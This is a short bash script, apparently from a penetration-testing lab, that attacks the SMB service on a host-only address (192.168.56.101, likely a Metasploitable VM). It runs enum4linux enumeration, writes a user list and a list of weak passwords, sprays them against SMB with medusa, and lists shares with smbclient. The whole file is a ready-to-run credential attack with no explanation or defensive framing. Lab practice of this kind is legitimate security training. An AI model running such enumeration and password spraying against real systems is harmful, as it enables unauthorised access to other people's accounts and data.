#!/bin/bash

enum4linux -a 192.168.56.101 | tee enum4_output.txt

echo -e "user\nmsfadmin\nservice" > smb_users.txt

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

smbclient -L //192.168.56.101 -U msfadmin